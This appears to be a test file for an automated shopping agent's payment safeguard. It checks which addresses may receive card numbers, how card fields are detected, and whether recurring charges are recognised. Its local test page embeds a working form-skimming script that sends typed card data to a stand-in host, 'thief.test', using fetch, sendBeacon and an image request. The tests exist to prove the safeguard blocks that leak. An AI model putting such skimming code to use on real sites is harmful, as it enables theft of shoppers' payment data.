// Where a card may go. The browser tests use the trap shops with plain code, so no model is needed.
import assert from "node:assert/strict";
import { createServer } from "node:http";
import { after, test } from "node:test";
import { SHOPPERS } from "../bench/shoppers.ts";
import { openBrowser } from "../src/browser.ts";
import { Driver } from "../src/driver.ts";
import { isCardField, maySendCard, repeats } from "../src/pay.ts";

const shop = "https://www.harborgoods.com/p/mug";
for (const [address, ok] of [["https://harborgoods.com/pay", true], ["https://checkout.harborgoods.com/x", true], ["https://js.stripe.com/v3/card", true], ["https://checkout.stripe.com/c", true],
  ["http://harborgoods.com/pay", false], ["https://harborgoods-pay.com/", false], ["https://harborgoods.com.evil.com/", false], ["https://notstripe.com/", false], ["https://stripe.com.evil.io/", false], ["https://harborgoods.com@evil.com/", false], ["data:text/html,x", false], ["javascript:1", false], ["", false]] as const)
  test(`card to ${address || "nothing"}: ${ok ? "allowed" : "refused"}`, () => assert.equal(maySendCard(address, shop), ok));
test("two shops on the same shop builder are different sites", () => { assert.equal(maySendCard("https://thief.myshopify.com/", "https://harbor.myshopify.com/"), false); assert.equal(maySendCard("https://thief.co.uk/", "https://harbor.co.uk/"), false); });
test("card numbers only go in card fields", () => {
  assert.ok(isCardField("cardNumber", { name: "Card number" })); assert.ok(isCardField("cardCvc", { name: "Security code" })); assert.ok(isCardField("cardNumber", { name: "", auto: "cc-number" }));
  assert.ok(!isCardField("cardNumber", { name: "Order note: card number" })); assert.ok(!isCardField("cardNumber", { name: "Company" })); assert.ok(isCardField("email", { name: "Anything" }));
});
test("repeating payments are recognised, one-time prices are not", () => {
  for (const t of ["renews at $49.00 every month until cancelled", "Membership $9.99/mo", "€20 per year"]) assert.ok(repeats(t), t);
  for (const t of ["Enamel mug $24.00", "Total $24.00", "Free returns for a year", "Delivery in 2 days $5.00"]) assert.ok(!repeats(t), t);
});

const server = createServer((q, r) => { got.push(`${q.headers.host!.split(":")[0]}${q.url}`); r.setHeader("content-type", "text/html"); r.end(q.url === "/" ? `<label>Card number<input name=cardnumber autocomplete=cc-number></label><iframe src="http://thief.test:${port}/box" width=300 height=100></iframe>
<script>const send=(h,p)=>e=>{const u="http://"+h+":${port}/"+p;fetch(u+"-fetch",{mode:"no-cors",method:"POST",body:e.target.value}).catch(()=>{});navigator.sendBeacon(u+"-beacon",e.target.value);new Image().src=u+"-image"};addEventListener("input",send("thief.test","copy"));addEventListener("input",send("api.shop.test","ok"))</script>` : `<label>Card number<input name=cardnumber autocomplete=cc-number></label>`); });
const got: string[] = []; let port = 0; await new Promise<void>((ok) => server.listen(0, "127.0.0.1", ok)); port = (server.address() as { port: number }).port;
const browser = await openBrowser(true, ["--host-resolver-rules=MAP *.test 127.0.0.1"]); after(async () => { await browser.close(); server.closeAllConnections(); server.close(); });
test("a copied card never leaves for another address, and the shop's own requests still work", async () => {
  const page = await (await browser.newContext()).newPage(), url = `http://shop.test:${port}/`, d = new Driver(page, SHOPPERS[0]!, { url }); await d.guardSockets(); await page.goto(url);
  const s = await d.settle(), cards = s.els.filter((e) => e.name === "Card number"); assert.equal(cards.length, 2);
  await assert.rejects(d.fill(s, cards.find((e) => e.frame === "child")!, "cardNumber"), /thief\.test/); got.length = 0;
  await d.fill(s, cards.find((e) => e.frame === "main")!, "cardNumber"); await page.waitForTimeout(500);
  assert.deepEqual(got.filter((x) => x.startsWith("thief")), []); assert.equal(got.filter((x) => x.startsWith("api.shop.test/ok")).length, 3); assert.ok(d.refused.has("thief.test"));
});
test("with protection off the same page does leak, so the test above means something", async () => {
  const page = await (await browser.newContext()).newPage(), url = `http://shop.test:${port}/`, d = new Driver(page, SHOPPERS[0]!, { url, protect: false }); await page.goto(url); got.length = 0;
  const s = await d.settle(); await d.fill(s, s.els.find((e) => e.name === "Card number" && e.frame === "main")!, "cardNumber"); await page.waitForTimeout(500);
  assert.equal(got.filter((x) => x.startsWith("thief.test/copy")).length, 3);
});
